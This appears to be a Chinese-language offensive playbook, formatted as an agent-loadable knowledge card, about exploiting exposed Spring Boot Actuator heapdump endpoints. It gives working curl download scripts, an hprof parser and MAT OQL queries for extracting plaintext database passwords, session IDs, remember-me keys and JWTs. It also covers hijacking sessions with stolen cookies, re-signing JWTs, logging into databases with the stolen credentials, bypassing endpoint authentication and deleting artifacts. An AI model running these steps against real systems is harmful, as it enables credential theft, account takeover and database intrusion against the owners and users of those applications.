---
title: Spring Boot Actuator heapdump 离线取证与凭据提取
categories: ["web"]
topics: ["heapdump 下载", "hprof 结构解析", "MAT OQL 检索", "明文口令与 JWT 定位"]
signals: ["/actuator/heapdump", "hprof", "OQL", "ThreadLocal", "HikariDataSource"]
load_when: 目标暴露 /actuator/heapdump 或已拿到 hprof 文件，需要从内存镜像里捞明文凭据、会话与 JWT 时
---

# Spring Boot Actuator heapdump 离线取证与凭据提取

> **适用版本**：Spring Boot 1.5.x（`/heapdump`，无前缀）／2.x（`/actuator/heapdump`，需 `management.endpoints.web.exposure.include` 含 `heapdump`）／3.x（同 2.x，端点默认不暴露）——三个大版本的 hprof 格式本身一致，差异在端点路径与暴露配置
> **最后更新**：2026-12-06
> **覆盖**：gzip 流式下载与完整性校验、hprof 二进制结构、Eclipse MAT 与 OQL 检索、`char[]`/`byte[]`/`HashMap`/`ThreadLocal` 定位明文口令与 JWT、Spring Security 会话键、数据源凭据还原
> **参考**：Eclipse MAT 文档、OpenJDK hprof 规范、JEP 254（Compact Strings）、Spring Security / HikariCP 源码

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`GET /actuator/heapdump` 返回 `Content-Type: application/octet-stream`，`Content-Disposition: attachment; filename="heapdump"`，且响应体以 `JAVA PROFILE 1.0.2`（或 gzip 魔数 `1f 8b`）开头——60 字节即可定性。

5 分钟命令清单：

```bash
# 1) 端点是否暴露（HEAD 足够，避免触发一次完整 dump）
curl -sI http://T:8080/actuator/heapdump | head -n 12
# 2) 端点清单里找 heapdump
curl -s http://T:8080/actuator | jq -r '._links | keys[]' | grep -i heap
# 3) 小体量试拉前 1MB，判断是否 gzip
curl -s -r 0-1048575 http://T:8080/actuator/heapdump -o /tmp/head.bin
file /tmp/head.bin; xxd -l 64 /tmp/head.bin
# 4) 确认压缩方式
curl -sI http://T:8080/actuator/heapdump | grep -i -E 'content-encoding|content-length|transfer-encoding'
# 5) 独立管理端口
for p in 8080 8081 9090; do curl -sI -m 3 -o /dev/null -w "$p %{http_code}\n" http://T:$p/actuator/heapdump; done
```

| 现象 | 推断 |
| --- | --- |
| 响应头 `Content-Encoding: gzip` 或首字节 `1f 8b` | 需先解压再分析 |
| 首字节 `4a 41 56 41`（"JAVA"） | 裸 hprof，可直接给 MAT |
| 返回 200 但 `Content-Length` 很小（几 KB） | 可能是错误页/鉴权跳转，看 body |
| 请求后目标 RT 骤增、内存上涨 | `HeapDump` 触发 Full GC，别连打 |
| 返回 `JAVA PROFILE 1.0.1` | 老 JVM（≤JDK6），对象 id 为 4 字节 |
| 返回 `JAVA PROFILE 1.0.2` + idSize=8 | 主流 JDK8/11/17，id 为 8 字节 |

## 核心知识点

### 1. hprof 文件结构（可手写解析器）

- 文件头：`JAVA PROFILE 1.0.2` + `0x00` 结束符 + `u4 idSize`（4 或 8）+ `u8 timestamp`（毫秒）。1.0.1 无 idSize 之外差异，但 id 固定 4 字节。
- 之后是**记录流**，每条记录：`u1 tag` + `u4 时间差` + `u4 长度` + 载荷。**全部大端序**。
- 关键 tag：`0x01 STRING`（UTF8，带 id）、`0x02 LOAD_CLASS`（classId + 类名 StringId）、`0x0C HEAP_DUMP`（1.0.1 单体）、`0x1C HEAP_DUMP_SEGMENT`（1.0.2 分片）、`0x2C HEAP_DUMP_END`、`0x0A/0x0B START_THREAD/END_THREAD`、`0x04/0x05 STACK_FRAME/STACK_TRACE`。
- 堆内子记录：`0x20 CLASS_DUMP`、`0x21 INSTANCE_DUMP`、`0x22 OBJ_ARRAY_DUMP`、`0x23 PRIMITIVE_ARRAY_DUMP`；GC Root 子 tag 为 `0xFF/0x01..0x08`（`ROOT_UNKNOWN`、`ROOT_JNI_GLOBAL`、`ROOT_JAVA_FRAME`、`ROOT_STICKY_CLASS`、`ROOT_THREAD_OBJECT` 等）。
- 自己写解析器时最常见的坑：`INSTANCE_DUMP` 的字段按 `CLASS_DUMP` 里的字段顺序紧排，**没有字段名**，必须先建立 classId → 字段表；`PRIMITIVE_ARRAY_DUMP` 的元素宽度取决于类型码。
- 实战中极少手写完整解析，但"能读头部 + 能定位 tag"足以做完整性校验和截断修复。

### 2. 从下载到可分析

- 下载：`curl -s http://T/actuator/heapdump -o heap.hprof.gz`，再 `gzip -t` 校验、`gzip -dc` 解压。若响应头声明了 `Content-Encoding: gzip`，**curl 不会自动解**，需 `--compressed` 或手动解。
- 大文件（常见 200MB–2GB）：`--limit-rate` 限速防止打崩目标；`-C -` 断点续传（服务端需支持 Range，实测 Boot 端点**不支持** Range，因此别指望续传）。
- 校验：`file heap.hprof` 应显示 `Java class data, version 1.0.2`；大小必须 8 字节对齐的近似整数倍；结尾应有 `HEAP_DUMP_END`（0x2C），否则是截断。
- 索引：`./ParseHeapDump.sh heap.hprof org.eclipse.mat.api:suspects org.eclipse.mat.api:overview`，生成 `heap_Leak_Suspects.zip` 等；一次索引后可反复用 OQL。
- 轻量替代：JDK8 的 `jhat heap.hprof`（已废弃，起 web 界面）、`jhsdb jmap --binaryheap --pid`（需活进程）。

### 3. MAT OQL 定位明文凭据

- 基本检索：

```sql
-- 所有长度 > 6 的 char[]（JDK8 字符串底层）
SELECT * FROM char[] c WHERE c.length > 6
-- 含关键字的 String（注意 JDK9+ 底层是 byte[]）
SELECT s FROM java.lang.String s WHERE s.toString().contains("jdbc:")
-- Spring 配置对象
SELECT * FROM org.springframework.core.env.MutablePropertySources
-- 数据源
SELECT * FROM com.zaxxer.hikari.HikariDataSource
```

- **版本分水岭（高频踩坑）**：JDK8 及以前 `java.lang.String.value` 是 `char[]`；JDK9+ 因 JEP 254 改为 `byte[] value` + `byte coder`（0=LATIN1，1=UTF16）。在 JDK17 的 dump 上 `SELECT * FROM char[]` 会几乎一无所获，必须改查 `byte[]`。
- 常用起点：`java.util.HashMap$Node`（配置 map、session map、headers）、`java.util.concurrent.ConcurrentHashMap$Node`、`java.util.Hashtable$Entry`、`java.util.LinkedHashMap$Entry`。
- `SELECT * FROM java.util.HashMap$Node n WHERE n.key != null` 后按 key 的 toString 过滤，能快速捞出 `password`、`secret`、`token` 这类键。
- 类名不一定在 classpath 可见（如目标自定义类），OQL 里用 `SELECT * FROM INSTANCEOF java.lang.Object o WHERE o.@class.name.toString().contains("Config")` 绕开。

### 4. Spring Security 会话与 JWT 定位

- 会话主体：`org.springframework.security.core.context.SecurityContextImpl` → 字段 `authentication` → `UsernamePasswordAuthenticationToken` → `principal`（通常是 `org.springframework.security.core.userdetails.User`，字段 `password` 可能为 `null`，视 `eraseCredentialsAfterAuthentication`）。
- 会话索引：`org.springframework.security.core.session.SessionRegistryImpl` → `principals`（`ConcurrentHashMap`）→ `SessionInformation`（含 `sessionId`、`lastRequest`），这是**伪造会话 cookie 的最佳来源**。
- Remember-Me：`TokenBasedRememberMeServices` / `PersistentTokenBasedRememberMeServices` → `tokenRepository`；`PersistentRememberMeToken` 里有 `series`、`tokenValue`、`username`，可直接拿来做 cookie 伪造（需目标 `key`，也在内存里）。
- JWT：先 `SELECT s FROM java.lang.String s WHERE s.toString().startsWith("eyJ")`（JWT 头 base64 常以 `eyJ` 开头）；再在 `java.util.HashMap` / `MimeHeaders` / `org.apache.tomcat.util.http.MimeHeaders` 里找 `Authorization` 的值。
- Spring Session：`org.springframework.session.MapSession` 的 `attributes` 是 `ConcurrentHashMap`，里面常直接躺着 `SPRING_SECURITY_CONTEXT`。
- 注意 `SecurityContextHolder` 用 `ThreadLocal` 存，线程池里的**残留上下文**会留在 `ThreadLocalMap` 中：`SELECT e FROM java.lang.ThreadLocal$ThreadLocalMap$Entry e`，可捞出已"登出"用户的凭据。

### 5. 数据源与明文口令还原

- HikariCP：`com.zaxxer.hikari.HikariDataSource` 字段 `username`、`password`、`jdbcUrl`；`HikariConfig` 里同样有一份（继承关系，两个对象都要看）。
- Druid：`com.alibaba.druid.pool.DruidDataSource` 字段 `username`、`password`、`url`；`DruidDataSourceStatManager` 的静态 `INSTANCES` map 持有全部实例，一次找全。
- Tomcat JDBC：`org.apache.tomcat.jdbc.pool.DataSource` → `poolProperties` → `password`；`org.apache.tomcat.jdbc.pool.PoolConfiguration` 接口实现类同样有。
- `java.sql.DriverManager` 的内部 `java.sql.DriverManager$DriverInfo` 持有 `connectionProperties`，其中常含 `user`、`password`（驱动注册时的原始值，绕过 Spring 打码）。
- 加密配置：若发现 `com.github.ulisesbocchio...JasyptStringEncryptor` 或 `EncryptablePropertySource`，从 `StringEncryptor` 对象里取 `password`（盐），再用 `ENC(...)` 密文离线解密。
- 打码只发生在 `/actuator/env` 的 HTTP 序列化，堆里是**原值**——这是 heapdump 相对 env 的核心优势。

## 攻击链与解题流程

### Step 1：探测并安全下载

**目的**：确认端点可用，拿到完整、未损坏的 hprof。
**命令**：

```bash
curl -sI http://T:8080/actuator/heapdump
curl -s --limit-rate 2m http://T:8080/actuator/heapdump -o heap.raw
file heap.raw
# 若是 gzip
gzip -t heap.raw && gzip -dc heap.raw > heap.hprof
ls -lh heap.raw heap.hprof
xxd -l 32 heap.hprof
```

**前提**：端点暴露且无鉴权；目标内存可控（dump 会触发 Full GC 并占用同等磁盘/内存）。
**失败分支**：401/403 → 先找 Actuator 鉴权绕过；返回 HTML → 命中错误页，检查 `Accept` 头与端口；下载中断 → 换 `--limit-rate` 更低值重试，注意端点不支持 Range 续传。

### Step 2：完整性校验与预处理

**目的**：排除截断/损坏，避免 MAT 报 `Invalid HPROF file`。
**命令**：

```bash
python3 - <<'PY'
import struct, sys
f = open('heap.hprof','rb')
hdr = f.read(19); print('header:', hdr)
id_size = struct.unpack('>I', f.read(4))[0]
ts = struct.unpack('>Q', f.read(8))[0]
print('idSize', id_size, 'ts', ts)
tags = {}
while True:
    head = f.read(9)
    if len(head) < 9: break
    tag = head[0]; ln = struct.unpack('>I', head[5:9])[0]
    tags[tag] = tags.get(tag,0)+1
    f.seek(ln, 1)
print('tags', {hex(k):v for k,v in tags.items()})
PY
```

**前提**：python3 可用；文件可 seek。
**失败分支**：`idSize` 不是 4/8 → 非标准 hprof（Android 变体）；无 `0x2c` → 截断，重下；header 非 `JAVA PROFILE` → 下载到的是压缩包或错误页。

### Step 3：MAT 索引与 OQL 扫凭据

**目的**：把 2GB 二进制变成可查询的索引，然后集中火力找凭据。
**命令**：

```bash
MAT=/opt/mat/ParseHeapDump.sh
$MAT heap.hprof org.eclipse.mat.api:suspects org.eclipse.mat.api:overview
# 用 OQL 控制台（MAT GUI）或 oql 命令行逐个执行
cat > creds.oql <<'OQL'
SELECT s FROM java.lang.String s WHERE s.toString().contains("jdbc:")
SELECT * FROM com.zaxxer.hikari.HikariDataSource
SELECT * FROM com.alibaba.druid.pool.DruidDataSource
SELECT e FROM java.lang.ThreadLocal$ThreadLocalMap$Entry e
OQL
```

**前提**：MAT 版本支持目标 JDK 的 class 文件（JDK17 建议 MAT ≥ 1.13）；机器内存 ≥ hprof 的 1.5 倍。
**失败分支**：MAT OOM → 加大 `-Xmx`（`MemoryAnalyzer.ini`）；OQL 结果过多 → 加 `WHERE` 收窄或先 `getObjects` 取 top；类不可见 → 用 `INSTANCEOF` + `@class.name` 字符串匹配。

### Step 4：会话/JWT 复现与越权验证

**目的**：把内存里的凭据转成可用的 HTTP 会话，验证危害。
**命令**：

```bash
# 拿到 sessionId 后直接带 cookie 打业务
curl -s -H 'Cookie: JSESSIONID=<from SessionInformation>' http://T:8080/api/me
# 拿到 JWT 后解 payload
echo '<jwt>' | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq .
# 拿到 remember-me 的 key 后可自签
```

**前提**：会话未过期；JWT 未启用强校验/短 TTL。
**失败分支**：session 已失效 → 从 `MapSession` 里挑 `lastAccessedTime` 最大的；JWT 过期 → 找 `signingKey`（`io.jsonwebtoken.security.Keys` 或 `MacProvider`）离线重签。

### Step 5：凭据横向与清理

**目的**：用数据源凭据推进到数据库/RCE，并清理临时文件。
**命令**：

```bash
mysql -h DB -u <user> -p'<pass>' -e 'select @@version, user()'
psql "postgresql://<user>:<pass>@DB:5432/app" -c 'select version()'
rm -f heap.raw heap.hprof creds.oql
```

**前提**：从目标可达数据库；凭据有网络 ACL 允许。
**失败分支**：连接被 ACL 拒 → 找目标上的 SSRF/端口转发；口令为 `ENC(...)` → 先取 `StringEncryptor` 盐离线解；口令被改 → 说明 dump 过旧。

## 常见变体与绕过

- **端点被鉴权**：`/actuator/heapdump` 常与 `/actuator/env` 一起被 Spring Security 保护；试 `management.endpoints.web.exposure` 泄漏、`/actuator/health` 放行后的路径混淆。
- **独立管理端口**：`management.server.port=8081` 时 heapdump 只在 8081，业务口 404 不代表不存在。
- **Spring Boot Admin 代理**：SBA 会把 `/instances/{id}/actuator/heapdump` 转发给客户端，拿到 SBA 未授权等价于拿到所有实例的 dump（需实测 SBA 版本）。
- **hprof 变体**：Android/ART 的 `JAVA PROFILE 1.0.3`、`hprof` 与 `phd`（IBM J9）格式不同，MAT 对 J9 dump 支持有限。
- **超大堆**：先用 `jmap -histo:live`（若拿到 shell）判断对象分布，再决定是否值得 dump。
- **dump 失败兜底**：目标堆太大导致端点 500，可改打 `/actuator/env` 读打码口令 + `/actuator/configprops` 交叉验证。
- **容器内**：`/tmp` 空间不足导致 dump 失败，日志里常见 `No space left on device`。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本 / 说明 |
| --- | --- |
| Eclipse MAT | ≥ 1.13（支持 JDK17 class 文件）；1.14/1.15 更稳 |
| JDK | 17+ 用于 `jhsdb`；JDK8 才有 `jhat` |
| python3 | 3.8+，做 header/tag 校验与裁剪 |
| MAT CLI | `ParseHeapDump.sh` / `MemoryAnalyzer.exe -consolelog` |
| VisualVM | 可选，活进程采样 |

### 模板一：下载 + 校验 + 解压

```bash
#!/usr/bin/env bash
set -e
T=${1:?target}
OUT=${2:-heap}
curl -s --limit-rate 3m "http://$T/actuator/heapdump" -o "$OUT.raw"
if [ "$(xxd -p -l2 "$OUT.raw")" = "1f8b" ]; then gzip -dc "$OUT.raw" > "$OUT.hprof"; else mv "$OUT.raw" "$OUT.hprof"; fi
head -c 16 "$OUT.hprof" | xxd
python3 - "$OUT.hprof" <<'PY'
import struct,sys
f=open(sys.argv[1],'rb'); print(f.read(19)); print('idSize',struct.unpack('>I',f.read(4))[0])
PY
```

### 模板二：OQL 凭据速查包

```sql
-- 1) JDK9+ 字符串（byte[]）
SELECT s FROM java.lang.String s
 WHERE s.toString().contains("password") OR s.toString().contains("jdbc:")
-- 2) JDK8 字符数组
SELECT * FROM char[] c WHERE c.length > 8
-- 3) 所有数据源
SELECT * FROM com.zaxxer.hikari.HikariDataSource
SELECT * FROM com.alibaba.druid.pool.DruidDataSource
-- 4) 线程残留上下文
SELECT e FROM java.lang.ThreadLocal$ThreadLocalMap$Entry e WHERE e.value != null
-- 5) 会话
SELECT * FROM org.springframework.security.core.session.SessionRegistryImpl
-- 6) JWT
SELECT s FROM java.lang.String s WHERE s.toString().startsWith("eyJ")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 在 JDK17 dump 上只查 `char[]` | 结果为空，误判"没有凭据" | 改查 `byte[]` 或直接 `String.toString().contains()` |
| 把 gzip 当 hprof 打开 | MAT 报 "Invalid HPROF file"、`file` 显示 `gzip compressed` | 看前两字节 `1f8b`，`gzip -t` 后解压 |
| 下载截断 | MAT 索引到一半抛异常 | 检查末尾是否有 `HEAP_DUMP_END`（0x2C） |
| 期望 dump 里有打码口令 | 看到 `******` 以为没价值 | 堆里是原值，只在 HTTP 回显时打码；直接搜 `HikariDataSource.password` |
| 连打 heapdump | 目标 OOM/超时，环境起不来 | 只打一次，估算堆大小后再决定；必要时先 `HEAD` |
| 忽略 Remember-Me key | 会话过期后无法复现 | 搜 `RememberMeServices` 的 `key` 字段，配合已泄露的 `series:token` 伪造 |
| 只看 `SecurityContext` | 找不到"已登出"用户 | 查 `ThreadLocalMap` 残留 |

## 进阶方向

- 写一个只读的 hprof 流式 grep：边下载边扫 `jdbc:`/`eyJ`/`password` 字节模式，避免落盘 2GB。
- 研究 `HeapDump` 端点的 `HeapDumper` 实现，判断能否通过参数控制 dump 范围（标准端点无参数，需核实第三方实现）。
- 把 `DruidDataSourceStatManager.INSTANCES` 当作"多数据源一览"，快速补齐分库分表凭据。
- 结合 `/actuator/env` 的 `spring.datasource.*` 与堆内 `HikariConfig` 做交叉验证，区分"配置值"与"实际生效值"。
- 对 JWT 场景追 `io.jsonwebtoken.impl.crypto` 的 `Signer`/`Key` 对象，评估离线重签可行性。

## 参考来源

1. Eclipse Memory Analyzer 文档 — https://eclipse.dev/mat/documentation/（访问于 2026-12-06）
2. MAT OQL 语法参考 — https://eclipse.dev/mat/documentation/0.13/oql.html（访问于 2026-12-06）
3. OpenJDK hprof 格式说明（Heap Dump Format） — https://hg.openjdk.org/jdk/jdk/file/tip/src/hotspot/share/services/heapDumper.cpp（访问于 2026-12-06）
4. JEP 254: Compact Strings — https://openjdk.org/jeps/254（访问于 2026-12-06）
5. Spring Boot Actuator heapdump 端点 — https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html#actuator.endpoints（访问于 2026-12-06）
6. Spring Security Session Management — https://docs.spring.io/spring-security/reference/servlet/authentication/session-management.html（访问于 2026-12-06）
7. HikariCP 官方仓库（配置字段） — https://github.com/brettwooldridge/HikariCP（访问于 2026-12-06）
8. Druid 连接池 Wiki — https://github.com/alibaba/druid/wiki（访问于 2026-12-06）
9. OWASP: Insecure Direct Object / 敏感信息泄露 — https://owasp.org/www-project-top-ten/（访问于 2026-12-06）
